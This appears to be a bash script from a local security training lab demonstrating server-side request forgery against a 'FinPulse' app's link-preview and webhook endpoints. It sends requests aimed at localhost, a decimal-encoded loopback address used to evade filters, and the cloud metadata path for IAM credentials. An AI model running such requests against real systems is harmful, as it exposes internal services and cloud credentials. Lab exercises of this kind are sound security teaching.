#!/usr/bin/env bash
# S7 – SSRF via link preview and webhooks (fake metadata service, no real outbound traffic)
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -s -G "$BASE/api/v1/link-preview" --data-urlencode 'url=https://example.com/' -H "Authorization: Bearer $ALICE"
show curl -i -s -G "$BASE/api/v1/link-preview" --data-urlencode 'url=http://127.0.0.1:3000/__lab/info' -H "Authorization: Bearer $ALICE"
show curl -i -s -G "$BASE/api/v1/link-preview" --data-urlencode 'url=http://2130706433/__lab/info' -H "Authorization: Bearer $ALICE"
ADMIN=$(login "$ADMIN_EMAIL" "$ADMIN_PW")
show curl -i -s -X POST "$BASE/api/v1/webhooks/test" -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role"}'
